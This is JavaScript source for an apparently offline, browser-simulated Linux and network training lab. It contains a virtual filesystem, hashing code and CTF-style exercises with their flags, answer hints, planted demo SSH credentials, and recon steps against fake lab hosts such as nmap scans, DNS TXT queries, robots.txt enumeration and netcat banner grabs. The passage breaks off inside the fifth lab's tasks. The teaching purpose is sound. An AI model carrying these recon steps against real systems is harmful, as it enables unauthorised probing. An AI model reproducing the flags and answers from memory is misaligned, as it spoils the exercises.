/* BLACK STROKE v5 — OFFLINE LINUX & NETWORK LABS ENGINE (Zero deps, 100% file:// safe) */
(function () {
  "use strict";

  var STORE_KEY = "bs_v5_labs_state_v1";
  var TE = new TextEncoder();
  var TD = new TextDecoder("utf-8", { fatal: false });

  function escHtml(s) {
    return String(s == null ? "" : s).replace(/[&<>"']/g, function (c) {
      return ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c];
    });
  }
  function clone(o) { return JSON.parse(JSON.stringify(o)); }
  function loadState() {
    try {
      var v = JSON.parse(localStorage.getItem(STORE_KEY) || "null");
      return v && typeof v === "object" ? v : { done: {}, flags: {}, fs: {}, xp: 0, active: "lab1" };
    } catch (e) { return { done: {}, flags: {}, fs: {}, xp: 0, active: "lab1" }; }
  }
  function saveState(st) { try { localStorage.setItem(STORE_KEY, JSON.stringify(st)); } catch (e) {} }

  /* ---------- Pure-JS MD5 & SHA-256 (works offline on file://) ---------- */
  function b2hex(b) {
    var s = "";
    for (var i = 0; i < b.length; i++) s += ("0" + b[i].toString(16)).slice(-2);
    return s;
  }
  var MD5_K = new Uint32Array(64);
  for (var mi = 0; mi < 64; mi++) MD5_K[mi] = Math.floor(Math.abs(Math.sin(mi + 1)) * 4294967296) >>> 0;
  var MD5_S = [7,12,17,22,7,12,17,22,7,12,17,22,7,12,17,22,5,9,14,20,5,9,14,20,5,9,14,20,5,9,14,20,4,11,16,23,4,11,16,23,4,11,16,23,4,11,16,23,6,10,15,21,6,10,15,21,6,10,15,21,6,10,15,21];
  function md5Hex(str) {
    var bytes = TE.encode(str), len = bytes.length, pad = ((len + 8) >> 6) * 64 + 64, buf = new Uint8Array(pad);
    buf.set(bytes); buf[len] = 0x80;
    var dv = new DataView(buf.buffer), bl = len * 8;
    dv.setUint32(pad - 8, bl >>> 0, true); dv.setUint32(pad - 4, Math.floor(bl / 4294967296) >>> 0, true);
    var a0=0x67452301,b0=0xefcdab89,c0=0x98badcfe,d0=0x10325476,M=new Uint32Array(16);
    for (var o=0;o<pad;o+=64){
      for (var j=0;j<16;j++) M[j]=dv.getUint32(o+j*4,true);
      var A=a0,B=b0,C=c0,D=d0;
      for (var i=0;i<64;i++){
        var F,g;
        if(i<16){F=(B&C)|(~B&D);g=i;}else if(i<32){F=(D&B)|(~D&C);g=(5*i+1)%16;}
        else if(i<48){F=B^C^D;g=(3*i+5)%16;}else{F=C^(B|~D);g=(7*i)%16;}
        var sm=(F+A+MD5_K[i]+M[g])>>>0,rt=((sm<<MD5_S[i])|(sm>>>(32-MD5_S[i])))>>>0;
        A=D;D=C;C=B;B=(B+rt)>>>0;
      }
      a0=(a0+A)>>>0;b0=(b0+B)>>>0;c0=(c0+C)>>>0;d0=(d0+D)>>>0;
    }
    var out=new Uint8Array(16),odv=new DataView(out.buffer);
    odv.setUint32(0,a0,true);odv.setUint32(4,b0,true);odv.setUint32(8,c0,true);odv.setUint32(12,d0,true);
    return b2hex(out);
  }
  var S256H=[],S256K=[];
  (function(){
    var p=2;
    while(S256K.length<64){
      var pr=true;for(var d=2;d*d<=p;d++)if(p%d===0){pr=false;break;}
      if(pr){
        if(S256H.length<8)S256H.push(Math.floor((Math.sqrt(p)%1)*4294967296)>>>0);
        S256K.push(Math.floor((Math.cbrt(p)%1)*4294967296)>>>0);
      }
      p++;
    }
  })();
  function rr32(x,n){return((x>>>n)|(x<<(32-n)))>>>0;}
  function sha256Hex(str){
    var bytes=TE.encode(str),bl=bytes.length*8,padLen=((bytes.length+8)>>6)*64+64,buf=new Uint8Array(padLen);
    buf.set(bytes);buf[bytes.length]=0x80;
    var dv=new DataView(buf.buffer);
    dv.setUint32(padLen-8,Math.floor(bl/4294967296)>>>0,false);dv.setUint32(padLen-4,bl>>>0,false);
    var H=S256H.slice(),w=new Uint32Array(64);
    for(var o=0;o<padLen;o+=64){
      for(var j=0;j<16;j++)w[j]=dv.getUint32(o+j*4,false);
      for(var k=16;k<64;k++){
        var s0=rr32(w[k-15],7)^rr32(w[k-15],18)^(w[k-15]>>>3);
        var s1=rr32(w[k-2],17)^rr32(w[k-2],19)^(w[k-2]>>>10);
        w[k]=(w[k-16]+s0+w[k-7]+s1)>>>0;
      }
      var a=H[0],b=H[1],c=H[2],d=H[3],e=H[4],f=H[5],g=H[6],h=H[7];
      for(var i=0;i<64;i++){
        var S1=rr32(e,6)^rr32(e,11)^rr32(e,25),ch=(e&f)^(~e&g),t1=(h+S1+ch+S256K[i]+w[i])>>>0;
        var S0=rr32(a,2)^rr32(a,13)^rr32(a,22),mj=(a&b)^(a&c)^(b&c),t2=(S0+mj)>>>0;
        h=g;g=f;f=e;e=(d+t1)>>>0;d=c;c=b;b=a;a=(t1+t2)>>>0;
      }
      H[0]=(H[0]+a)>>>0;H[1]=(H[1]+b)>>>0;H[2]=(H[2]+c)>>>0;H[3]=(H[3]+d)>>>0;
      H[4]=(H[4]+e)>>>0;H[5]=(H[5]+f)>>>0;H[6]=(H[6]+g)>>>0;H[7]=(H[7]+h)>>>0;
    }
    var out=new Uint8Array(32),odv=new DataView(out.buffer);
    for(var idx=0;idx<8;idx++)odv.setUint32(idx*4,H[idx],false);
    return b2hex(out);
  }

  function b64enc(str) {
    var bytes = TE.encode(str), bin = "";
    for (var i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
    return btoa(bin);
  }
  function b64dec(str) {
    var clean = String(str || "").replace(/\s+/g, "");
    var bin = atob(clean), bytes = new Uint8Array(bin.length);
    for (var i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
    return TD.decode(bytes);
  }
  function rot13(s) {
    return s.replace(/[A-Za-z]/g, function (c) {
      var b = c <= "Z" ? 65 : 97;
      return String.fromCharCode(((c.charCodeAt(0) - b + 13) % 26) + b);
    });
  }

  /* ---------- Virtual Filesystem Helpers ---------- */
  function D(children, perms, owner) {
    return { type: "dir", perms: perms == null ? 0o755 : perms, owner: owner || "agent", group: owner || "agent", children: children || {}, mtime: "Dec 29 11:00" };
  }
  function F(content, perms, owner) {
    return { type: "file", perms: perms == null ? 0o644 : perms, owner: owner || "agent", group: owner || "agent", content: String(content == null ? "" : content), mtime: "Dec 29 11:00" };
  }
  function L(target, owner) {
    return { type: "link", perms: 0o777, owner: owner || "agent", group: owner || "agent", target: target, mtime: "Dec 29 11:00" };
  }

  function baseRoot() {
    return D({
      bin: D({ bash: F("#!/bin/sh\n# virtual shell", 0o755, "root"), ls: F("ELF virtual", 0o755, "root"), grep: F("ELF virtual", 0o755, "root"), nmap: F("ELF virtual", 0o755, "root") }, 0o755, "root"),
      etc: D({
        hostname: F("blackstroke\n", 0o644, "root"),
        hosts: F("127.0.0.1\tlocalhost blackstroke\n10.10.10.1\tgateway.lab\n10.10.10.5\ttarget.lab\n10.10.10.20\tdev.target.lab\n", 0o644, "root"),
        passwd: F("root:x:0:0:root:/root:/bin/bash\nagent:x:1000:1000:BlackStroke Agent:/home/agent:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n", 0o644, "root"),
        "os-release": F("PRETTY_NAME=\"BlackStroke Lab OS 5.2 (Virtual VFS)\"\nID=blackstroke\nVERSION_ID=\"5.2\"\n", 0o644, "root"),
        resolv_conf: F("nameserver 10.10.10.1\nsearch lab\n", 0o644, "root")
      }, 0o755, "root"),
      home: D({
        agent: D({}, 0o755, "agent")
      }, 0o755, "root"),
      root: D({
        "root_note.txt": F("Virtual root dir (demo only).\n", 0o600, "root")
      }, 0o700, "root"),
      tmp: D({}, 0o777, "root"),
      var: D({
        log: D({
          "syslog": F("Dec 29 10:01:02 blackstroke systemd[1]: Started Lab VLAN 10.10.10.0/24\nDec 29 10:02:14 blackstroke sshd[412]: Listening on 0.0.0.0:22\n", 0o644, "root")
        }, 0o755, "root")
      }, 0o755, "root")
    }, 0o755, "root");
  }

  function normPath(cwd, p) {
    var raw = String(p || "");
    if (!raw || raw === "~") raw = "/home/agent";
    else if (raw.indexOf("~/") === 0) raw = "/home/agent/" + raw.slice(2);
    var full = raw[0] === "/" ? raw : (cwd === "/" ? "/" + raw : cwd + "/" + raw);
    var parts = full.split("/"), stack = [];
    for (var i = 0; i < parts.length; i++) {
      var seg = parts[i];
      if (!seg || seg === ".") continue;
      if (seg === "..") stack.pop();
      else stack.push(seg);
    }
    return "/" + stack.join("/");
  }

  function getNode(root, absPath, followLink, depth) {
    var d = depth || 0;
    if (d > 8) return null;
    if (absPath === "/") return root;
    var parts = absPath.slice(1).split("/"), cur = root;
    for (var i = 0; i < parts.length; i++) {
      if (!cur || cur.type !== "dir") return null;
      var nxt = cur.children[parts[i]];
      if (!nxt) return null;
      if (nxt.type === "link" && (followLink !== false || i < parts.length - 1)) {
        var baseDir = "/" + parts.slice(0, i).join("/");
        var resolved = normPath(baseDir === "/" ? "/" : baseDir, nxt.target);
        cur = getNode(root, resolved, true, d + 1);
      } else {
        cur = nxt;
      }
    }
    return cur;
  }

  function getParent(root, absPath) {
    if (absPath === "/") return { parent: null, name: "", parentPath: "/" };
    var idx = absPath.lastIndexOf("/");
    var pp = idx === 0 ? "/" : absPath.slice(0, idx);
    var nm = absPath.slice(idx + 1);
    return { parent: getNode(root, pp, true), name: nm, parentPath: pp };
  }

  function fmtPerms(node) {
    var lead = node.type === "dir" ? "d" : (node.type === "link" ? "l" : "-");
    var p = node.perms == null ? 0o644 : node.perms;
    function tri(v) { return ((v & 4) ? "r" : "-") + ((v & 2) ? "w" : "-") + ((v & 1) ? "x" : "-"); }
    return lead + tri((p >> 6) & 7) + tri((p >> 3) & 7) + tri(p & 7);
  }
  function canRead(user, node) {
    if (!node) return false;
    if (user === "root") return true;
    var p = node.perms == null ? 0o644 : node.perms;
    return node.owner === user ? Boolean(p & 0o400) : Boolean(p & 0o004);
  }
  function canWrite(user, node) {
    if (!node) return false;
    if (user === "root") return true;
    var p = node.perms == null ? 0o644 : node.perms;
    return node.owner === user ? Boolean(p & 0o200) : Boolean(p & 0o002);
  }
  function writeFileVFS(root, user, absPath, content, append) {
    var info = getParent(root, absPath);
    if (!info.parent || info.parent.type !== "dir") return "No such file or directory";
    if (!canWrite(user, info.parent)) return "Permission denied";
    var ex = info.parent.children[info.name];
    if (ex && ex.type === "dir") return "Is a directory";
    if (ex && !canWrite(user, ex)) return "Permission denied";
    if (ex && append) ex.content = (ex.content || "") + content;
    else info.parent.children[info.name] = F(content, ex ? ex.perms : 0o644, user);
    return null;
  }
  function nodeSize(node) {
    if (node.type === "dir") return 4096;
    if (node.type === "link") return node.target.length;
    return (node.content || "").length;
  }
  function humanSize(n) {
    if (n < 1024) return String(n);
    if (n < 1048576) return (n / 1024).toFixed(1) + "K";
    return (n / 1048576).toFixed(1) + "M";
  }
  function globToRx(pat) {
    var esc = String(pat).replace(/[.+^${}()|[\]\\]/g, "\\$&").replace(/\*/g, ".*").replace(/\?/g, ".");
    return new RegExp("^" + esc + "$");
  }
  function expandGlobs(root, cwd, tokens) {
    var out = [];
    tokens.forEach(function (tk) {
      if (tk.quoted || (tk.val.indexOf("*") < 0 && tk.val.indexOf("?") < 0)) { out.push(tk.val); return; }
      var slash = tk.val.lastIndexOf("/");
      var dirRaw = slash >= 0 ? tk.val.slice(0, slash + 1) : "";
      var pat = slash >= 0 ? tk.val.slice(slash + 1) : tk.val;
      var absDir = normPath(cwd, dirRaw || ".");
      var dNode = getNode(root, absDir, true);
      if (!dNode || dNode.type !== "dir") { out.push(tk.val); return; }
      var rx = globToRx(pat), hits = [];
      Object.keys(dNode.children).sort().forEach(function (name) {
        if (name[0] === "." && pat[0] !== ".") return;
        if (rx.test(name)) hits.push(dirRaw + name);
      });
      if (hits.length) hits.forEach(function (h) { out.push(h); });
      else out.push(tk.val);
    });
    return out;
  }
  function parseChmod(curPerms, spec) {
    if (/^[0-7]{3,4}$/.test(spec)) return parseInt(spec, 8) & 0o777;
    var p = curPerms == null ? 0o644 : curPerms;
    var parts = spec.split(",");
    for (var i = 0; i < parts.length; i++) {
      var m = parts[i].match(/^([ugoa]*)([+\-=])([rwx]+)$/);
      if (!m) return null;
      var who = m[1] || "a", op = m[2], rw = m[3];
      var bits = (rw.indexOf("r") >= 0 ? 4 : 0) | (rw.indexOf("w") >= 0 ? 2 : 0) | (rw.indexOf("x") >= 0 ? 1 : 0);
      var shifts = [];
      if (who.indexOf("a") >= 0) shifts = [6, 3, 0];
      else {
        if (who.indexOf("u") >= 0) shifts.push(6);
        if (who.indexOf("g") >= 0) shifts.push(3);
        if (who.indexOf("o") >= 0) shifts.push(0);
      }
      shifts.forEach(function (sh) {
        if (op === "+") p |= (bits << sh);
        else if (op === "-") p &= ~(bits << sh);
        else { p &= ~(7 << sh); p |= (bits << sh); }
      });
    }
    return p & 0o777;
  }

  /* ---------- Virtual Lab Network (10.10.10.0/24) ---------- */
  var LAB_NET = {
    dns: {
      "target.lab": {
        A: ["10.10.10.5"],
        NS: ["ns1.target.lab."],
        MX: ["10 mail.target.lab."],
        TXT: ["\"v=spf1 -all\"", "\"bs-dns-hint=check /robots.txt on http://10.10.10.5\"", "\"flag-part=BS{d1g_txt_r3c0n_ok}\""]
      },
      "dev.target.lab": {
        A: ["10.10.10.20"],
        CNAME: [],
        TXT: ["\"staging-only: SSH demo creds agent:blackstroke\""]
      },
      "gateway.lab": { A: ["10.10.10.1"], TXT: ["\"BlackStroke Lab Router\""] },
      "localhost": { A: ["127.0.0.1"] }
    },
    hosts: {
      "127.0.0.1": {
        name: "blackstroke", rtt: 0.04, ttl: 64, os: "Linux 6.x (BlackStroke Virtual)",
        ports: {
          22: { state: "closed", svc: "ssh", ver: "" }
        }
      },
      "10.10.10.1": {
        name: "gateway.lab", rtt: 1.2, ttl: 64, os: "Linux RouterOS (sim)",
        ports: {
          53: { state: "open", svc: "domain", ver: "dnsmasq 2.89", banner: "Lab DNS Server" }
        }
      },
      "10.10.10.5": {
        name: "target.lab", rtt: 14.6, ttl: 63, os: "Linux 5.15 Ubuntu (sim)",
        ports: {
          21: { state: "filtered", svc: "ftp", ver: "" },
          22: { state: "open", svc: "ssh", ver: "OpenSSH 8.9p1 Ubuntu", banner: "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6" },
          80: { state: "open", svc: "http", ver: "nginx 1.24.0", banner: "HTTP/1.1 200 OK" },
          443: { state: "closed", svc: "https", ver: "" },
          3306: { state: "filtered", svc: "mysql", ver: "" },
          9001: { state: "open", svc: "ctf-banner", ver: "BS-Listener 1.0", banner: "BLACKSTROKE NC LISTENER READY\nSend 'FLAG' or read banner:\nBS{nc_b4nn3r_gr4b_9001}\n" }
        },
        http: {
          80: {
            "/": {
              status: "200 OK",
              headers: { "Server": "nginx/1.24.0", "Content-Type": "text/html", "X-Lab-Note": "Try /robots.txt" },
              body: "<!doctype html><html><title>target.lab</title><body>\n<h1>Target Lab Portal</h1>\n<p>Nothing public here. Crawlers should obey robots.txt.</p>\n<!-- hint: curl http://10.10.10.5/robots.txt -->\n</body></html>\n"
            },
            "/robots.txt": {
              status: "200 OK",
              headers: { "Server": "nginx/1.24.0", "Content-Type": "text/plain" },
              body: "User-agent: *\nDisallow: /s3cr3t-flag.txt\nDisallow: /api/status\n"
            },
            "/s3cr3t-flag.txt": {
              status: "200 OK",
              headers: { "Server": "nginx/1.24.0", "Content-Type": "text/plain" },
              body: "CONGRATS! You enumerated target.lab!\nFLAG: BS{nm4p_cur1_r3c0n_m4st3r}\n"
            },
            "/api/status": {
              status: "200 OK",
              headers: { "Server": "nginx/1.24.0", "Content-Type": "application/json" },
              body: "{\"service\":\"target.lab\",\"status\":\"online\",\"internal_host\":\"dev.target.lab (10.10.10.20)\"}\n"
            }
          }
        }
      },
      "10.10.10.20": {
        name: "dev.target.lab", rtt: 19.3, ttl: 63, os: "Debian 12 (sim)",
        sshCreds: { agent: "blackstroke" },
        ports: {
          22: { state: "open", svc: "ssh", ver: "OpenSSH 9.2p1 Debian", banner: "SSH-2.0-OpenSSH_9.2p1 Debian-2" },
          8080: { state: "open", svc: "http-proxy", ver: "Python/3.11 http.server", banner: "HTTP/1.0 200 OK" }
        },
        http: {
          8080: {
            "/": {
              status: "200 OK",
              headers: { "Server": "SimpleHTTP/0.6 Python/3.11", "Content-Type": "text/plain" },
              body: "Dev box online. Try ssh agent@10.10.10.20 (check dig dev.target.lab TXT).\n"
            }
          }
        }
      }
    }
  };
  function resolveHost(h) {
    if (!h) return null;
    if (LAB_NET.hosts[h]) return h;
    var low = h.toLowerCase().replace(/\.$/, "");
    if (LAB_NET.dns[low] && LAB_NET.dns[low].A && LAB_NET.dns[low].A[0]) return LAB_NET.dns[low].A[0];
    return null;
  }

  /* ---------- Command Reference Catalog ---------- */
  var CMD_CATALOG = [
    { cat: "NAVIGATION & FILES (REAL VFS)", net: false, cmds: ["pwd","ls","cd","mkdir","touch","rm","rmdir","cp","mv","ln","tree","find","stat","file","du","df","basename","dirname","realpath"] },
    { cat: "READING, TEXT & PIPES (REAL VFS)", net: false, cmds: ["cat","tac","head","tail","nl","wc","grep","egrep","sort","uniq","cut","tr","sed","awk","diff","strings","echo","printf","tee","rev","seq","paste","clear","less","more","expr"] },
    { cat: "PERMISSIONS, SYSTEM & SHELL", net: false, cmds: ["chmod","chown","whoami","id","groups","hostname","uname","uptime","date","cal","env","printenv","export","unset","alias","unalias","history","which","type","ps","free","lscpu","sudo","su","exit","true","false","man","help","commands"] },
    { cat: "ENCODING, HASHING & ARCHIVES (OFFLINE)", net: false, cmds: ["base64","base32","rot13","xxd","hexdump","md5sum","sha256sum","tar","gzip","gunzip","zip","unzip"] },
    { cat: "NETWORK & RECON (VIRTUAL LAB VLAN 10.10.10.0/24)", net: true, cmds: ["ping","nmap","curl","wget","nc","netcat","dig","nslookup","host","whois","ssh","ip","ifconfig","ss","netstat","arp","route","traceroute"] }
  ];

  var MAN_PAGES = {
    ls: "ls [-l] [-a] [-h] [-R] [PATH]  — List directory entries (dotfiles need -a).",
    cd: "cd [DIR|~|-]  — Change current working directory.",
    pwd: "pwd  — Print current working directory path.",
    mkdir: "mkdir [-p] DIR...  — Create directories inside VFS (-p creates parents).",
    rm: "rm [-r|-rf|-f] PATH...  — Remove files or directories from VFS.",
    cp: "cp [-r] SRC DST  — Copy file or directory inside VFS.",
    mv: "mv SRC DST  — Move or rename file/directory.",
    cat: "cat [-n] FILE...  — Print file contents (or stdin).",
    grep: "grep [-i] [-n] [-v] [-c] [-r] [-o] PATTERN [PATH...]  — Filter matching lines.",
    find: "find [PATH] [-name PAT] [-iname PAT] [-type f|d|l] [-perm NNN] [-empty]",
    chmod: "chmod MODE FILE...  — Change permissions (e.g. 644, 755, +r, u+x, go-w).",
    sort: "sort [-r] [-n] [-u] [FILE]  — Sort input lines.",
    uniq: "uniq [-c] [-d] [FILE]  — Collapse adjacent duplicate lines.",
    wc: "wc [-l] [-w] [-c] [FILE]  — Count lines, words, bytes.",
    base64: "base64 [-d] [FILE]  — Encode or decode Base64 offline.",
    tar: "tar [-c|-x|-t] [-z] [-v] -f ARCHIVE [PATHS]  — Pack/list/extract VFS archives.",
    ping: "ping [-c N] HOST  — Send simulated ICMP echoes to Lab VLAN hosts.",
    nmap: "nmap [-p PORTS|-p-] [-sV] [-sC] [-A] [-O] [-oN FILE] HOST  — Scan virtual Lab VLAN.",
    curl: "curl [-I|-i|-s|-v|-o FILE|-X METHOD|-d DATA] URL  — Fetch virtual HTTP endpoints.",
    wget: "wget [-O FILE] URL  — Download virtual HTTP file directly into VFS.",
    dig: "dig [@server] DOMAIN [A|TXT|MX|NS|ANY|AXFR] [+short]  — Query Lab DNS.",
    nc: "nc HOST PORT  — Banner-grab or send stdin to a virtual Lab TCP port.",
    ssh: "ssh USER@HOST  — Virtual SSH to dev.target.lab (check DNS TXT for creds).",
    md5sum: "md5sum [FILE]  — Pure-JS MD5 hash.",
    sha256sum: "sha256sum [FILE]  — Pure-JS SHA-256 hash."
  };

  /* ---------- Guided Lab Definitions (Auto-Spawning Prerequisites) ---------- */
  function makeAuthLog() {
    var rows = [
      "Dec 29 08:11:02 srv auth: FAILED login user=admin ip=192.168.1.44",
      "Dec 29 08:12:19 srv auth: ACCEPTED key user=deploy ip=10.10.10.12",
      "Dec 29 08:15:01 srv cron: session opened for user root",
      "Dec 29 08:19:44 srv auth: FAILED login user=root ip=45.33.12.9",
      "Dec 29 08:23:10 srv auth: NOTE rotation complete; ref=none",
      "Dec 29 08:29:05 srv auth: FAILED login user=guest ip=172.16.0.9",
      "Dec 29 08:31:57 srv auth: TOKEN issued user=agent value=BS{gr3p_l0g_hunt3r_01}",
      "Dec 29 08:33:12 srv auth: session closed for user deploy",
      "Dec 29 08:40:00 srv cron: cleanup tmp finished",
      "Dec 29 08:44:22 srv auth: FAILED login user=test ip=10.10.10.99"
    ];
    return rows.join("\n") + "\n";
  }

  function makeAccessLog() {
    return [
      "10.10.10.8 - - [29/Dec/2026:09:01:10 +0500] \"GET /index.html HTTP/1.1\" 200 1024",
      "10.10.10.9 - - [29/Dec/2026:09:01:14 +0500] \"GET /about.html HTTP/1.1\" 200 842",
      "10.10.10.8 - - [29/Dec/2026:09:01:18 +0500] \"GET /admin.php HTTP/1.1\" 404 162",
      "10.10.10.12 - - [29/Dec/2026:09:01:22 +0500] \"GET /backup.zip HTTP/1.1\" 404 162",
      "10.10.10.8 - - [29/Dec/2026:09:01:30 +0500] \"GET /robots.txt HTTP/1.1\" 200 72",
      "10.10.10.15 - - [29/Dec/2026:09:01:41 +0500] \"POST /login HTTP/1.1\" 403 310",
      "10.10.10.8 - - [29/Dec/2026:09:01:55 +0500] \"GET /secret-path HTTP/1.1\" 404 162",
      "10.10.10.9 - - [29/Dec/2026:09:02:02 +0500] \"GET /favicon.ico HTTP/1.1\" 200 512"
    ].join("\n") + "\n";
  }

  var LABS = [
    {
      id: "lab1",
      short: "LAB 01: NAV & HIDDEN",
      title: "Linux 01 — Navigation & Hidden Files",
      prereq: "None (auto-loads readme, dotfile & auth.log)",
      xp: 100,
      flag: "BS{gr3p_l0g_hunt3r_01}",
      desc: "Learn the four bread-and-butter commands every CTF player runs in the first 30 seconds on a Linux box. Everything is pre-spawned in /home/agent.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          "readme.txt": F("Welcome to BlackStroke Labs!\nSomething is hidden right in this directory.\nStandard 'ls' hides files starting with a dot (.).\n"),
          ".hidden_hint": F("Good eye! Check the 'logs' directory and search auth.log for 'TOKEN'.\n"),
          logs: D({
            "auth.log": F(makeAuthLog()),
            "notes.txt": F("Just decoy notes so you filter with grep instead of reading manually.\n")
          })
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "ls -la", text: "List ALL files including hidden dotfiles in /home/agent.", hint: "Run: ls -la   (or ls -a)", check: function (ctx) { return ctx.cmd === "ls" && ctx.raw.indexOf("a") >= 0 && ctx.args.join(" ").indexOf("-") >= 0; } },
        { id: "t2", cmd: "cat .hidden_hint", text: "Read the hidden file you just discovered.", hint: "Run: cat .hidden_hint", check: function (ctx) { return ctx.cmd === "cat" && ctx.out.indexOf("logs") >= 0; } },
        { id: "t3", cmd: "cd logs", text: "Move into the logs directory.", hint: "Run: cd logs", check: function (ctx) { return ctx.cwd === "/home/agent/logs"; } },
        { id: "t4", cmd: "grep TOKEN auth.log", text: "Filter auth.log to extract the TOKEN line containing the flag.", hint: "Run: grep TOKEN auth.log", check: function (ctx) { return ctx.cmd === "grep" && ctx.out.indexOf("BS{gr3p_l0g_hunt3r_01}") >= 0; } }
      ]
    },
    {
      id: "lab2",
      short: "LAB 02: FILES & DIRS",
      title: "Linux 02 — Create, Copy, Move & Clean",
      prereq: "Auto-loads staging/ workspace",
      xp: 120,
      flag: "BS{f1l3_0ps_cl34n}",
      desc: "Practice real filesystem mutations in the VFS. Every command below actually modifies the folder tree and is graded on the final filesystem state.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          "mission.txt": F("Goal:\n1) mkdir -p vault/archive\n2) cp staging/backup_key.txt vault/\n3) mv staging/report.txt vault/archive/\n4) rm staging/junk.tmp\n"),
          staging: D({
            "backup_key.txt": F("KEY=BLACKSTROKE-VAULT-VERIFIED\n"),
            "report.txt": F("Quarterly BlackStroke exercise summary.\n"),
            "junk.tmp": F("delete me\n")
          })
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "mkdir -p vault/archive", text: "Create nested directories vault/archive.", hint: "Run: mkdir -p vault/archive", check: function (ctx) { var n = getNode(ctx.root, "/home/agent/vault/archive", true); return Boolean(n && n.type === "dir"); } },
        { id: "t2", cmd: "cp staging/backup_key.txt vault/", text: "Copy backup_key.txt into vault/ (keep original in staging/).", hint: "Run: cp staging/backup_key.txt vault/", check: function (ctx) { return Boolean(getNode(ctx.root, "/home/agent/vault/backup_key.txt", true) && getNode(ctx.root, "/home/agent/staging/backup_key.txt", true)); } },
        { id: "t3", cmd: "mv staging/report.txt vault/archive/", text: "Move report.txt into vault/archive/.", hint: "Run: mv staging/report.txt vault/archive/", check: function (ctx) { return Boolean(getNode(ctx.root, "/home/agent/vault/archive/report.txt", true) && !getNode(ctx.root, "/home/agent/staging/report.txt", true)); } },
        { id: "t4", cmd: "rm staging/junk.tmp", text: "Remove the temporary file staging/junk.tmp.", hint: "Run: rm staging/junk.tmp", check: function (ctx) { return !getNode(ctx.root, "/home/agent/staging/junk.tmp", true); } }
      ]
    },
    {
      id: "lab3",
      short: "LAB 03: PERMS & FIND",
      title: "Linux 03 — Hunting & Unlocking Permissions",
      prereq: "Auto-loads locked 000 secret inside ops/",
      xp: 150,
      flag: "BS{chm0d_unl0ck3d_644}",
      desc: "A secret file is buried inside nested directories with mode 000 (----------). Find it, inspect its permissions, unlock read access, and read the flag.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          "brief.txt": F("Somewhere under ops/ is a hidden file matching *secret* with zero read permissions.\n"),
          ops: D({
            alpha: D({ "readme.txt": F("decoy\n") }),
            deep: D({
              dir: D({
                "noise.log": F("nothing here\n"),
                ".secret_key": F("UNLOCKED! Flag: BS{chm0d_unl0ck3d_644}\n", 0o000, "agent")
              })
            })
          })
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "find . -name \"*secret*\"", text: "Locate the hidden secret file under /home/agent.", hint: "Run: find ops -name \"*secret*\"   (or find . -name \"*secret*\")", check: function (ctx) { return ctx.cmd === "find" && ctx.out.indexOf(".secret_key") >= 0; } },
        { id: "t2", cmd: "ls -l ops/deep/dir/.secret_key", text: "Inspect the file's permission string (----------).", hint: "Run: ls -l ops/deep/dir/.secret_key", check: function (ctx) { return ctx.cmd === "ls" && ctx.out.indexOf("----------") >= 0; } },
        { id: "t3", cmd: "chmod +r ops/deep/dir/.secret_key", text: "Make .secret_key readable (chmod 644 or chmod +r).", hint: "Run: chmod 644 ops/deep/dir/.secret_key", check: function (ctx) { var n = getNode(ctx.root, "/home/agent/ops/deep/dir/.secret_key", true); return Boolean(n && (n.perms & 0o400)); } },
        { id: "t4", cmd: "cat ops/deep/dir/.secret_key", text: "Read the unlocked secret file.", hint: "Run: cat ops/deep/dir/.secret_key", check: function (ctx) { return ctx.cmd === "cat" && ctx.out.indexOf("BS{chm0d_unl0ck3d_644}") >= 0; } }
      ]
    },
    {
      id: "lab4",
      short: "LAB 04: PIPES & BASE64",
      title: "Linux 04 — Text Pipes, Counts & Base64",
      prereq: "Auto-loads access.log & encoded.b64",
      xp: 160,
      flag: "BS{p1p3s_4nd_b64_f0r_th3_w1n}",
      desc: "Chain commands with pipes (|), count lines, sort entries, and decode an obfuscated token completely offline.",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          data: D({
            "access.log": F(makeAccessLog()),
            "encoded.b64": F(b64enc("Flag: BS{p1p3s_4nd_b64_f0r_th3_w1n}\n") + "\n")
          })
        };
        return r;
      },
      tasks: [
        { id: "t1", cmd: "grep 404 data/access.log", text: "Filter only HTTP 404 requests from access.log.", hint: "Run: grep 404 data/access.log", check: function (ctx) { return ctx.cmd === "grep" && ctx.out.indexOf("admin.php") >= 0; } },
        { id: "t2", cmd: "sort data/access.log", text: "Sort access.log (try piping: cut -d \" \" -f 1 data/access.log | sort | uniq -c).", hint: "Run: sort data/access.log   or pipe into uniq -c", check: function (ctx) { return ctx.usedCmds.indexOf("sort") >= 0; } },
        { id: "t3", cmd: "wc -l data/access.log", text: "Count the total number of lines in access.log.", hint: "Run: wc -l data/access.log", check: function (ctx) { return ctx.usedCmds.indexOf("wc") >= 0 && ctx.out.indexOf("8") >= 0; } },
        { id: "t4", cmd: "base64 -d data/encoded.b64", text: "Decode data/encoded.b64 to reveal the flag.", hint: "Run: base64 -d data/encoded.b64", check: function (ctx) { return ctx.cmd === "base64" && ctx.out.indexOf("BS{p1p3s_4nd_b64_f0r_th3_w1n}") >= 0; } }
      ]
    },
    {
      id: "lab5",
      short: "LAB 05: NET RECON",
      title: "Network 01 — Virtual VLAN Recon",
      prereq: "Lab VLAN 10.10.10.0/24 active (simulated)",
      xp: 200,
      flag: "BS{nm4p_cur1_r3c0n_m4st3r}",
      desc: "Safe offline recon against simulated target target.lab (10.10.10.5). Verify reachability, scan ports, query DNS TXT, and fetch hidden HTTP paths. Bonus: try nc 10.10.10.5 9001 or ssh agent@dev.target.lab!",
      setup: function () {
        var r = baseRoot();
        r.children.home.children.agent.children = {
          "scope.txt": F("Authorized Lab Scope:\n- target.lab (10.10.10.5)\n- dev.target.lab (10.10.10.20)\n- gateway.lab (10.10.10.1)\n\nAll packets stay inside the browser simulator.\n")
        };
        return r;
      },
      tasks: [
